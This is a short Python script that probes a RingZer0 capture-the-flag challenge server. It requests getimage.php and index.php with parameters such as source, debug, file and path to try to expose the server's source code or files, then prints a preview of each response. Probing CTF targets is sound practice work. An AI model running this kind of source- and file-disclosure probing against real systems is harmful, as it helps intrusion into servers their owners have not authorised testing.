#!/usr/bin/env python3
import hashlib
import re

import requests

ROOT = "http://challenges.ringzer0ctf.com:10327"
URLS = [
    "/getimage.php?source",
    "/getimage.php?source=1",
    "/getimage.php?show_source=1",
    "/getimage.php?debug=1",
    "/getimage.php?view=source",
    "/getimage.php?s=1",
    "/getimage.php?file=getimage.php",
    "/getimage.php?path=getimage.php",
    "/getimage.php?src=getimage.php",
    "/index.php?source=1",
    "/index.php?debug=1",
]

for u in URLS:
    r = requests.get(ROOT + u, timeout=8)
    text = re.sub(rb"[^ -~\n\r\t]", b".", r.content[:500]).decode("latin1", "replace").replace("\n", "\\n")
    print(u, r.status_code, r.headers.get("content-type"), len(r.content), hashlib.sha256(r.content).hexdigest()[:12], text)
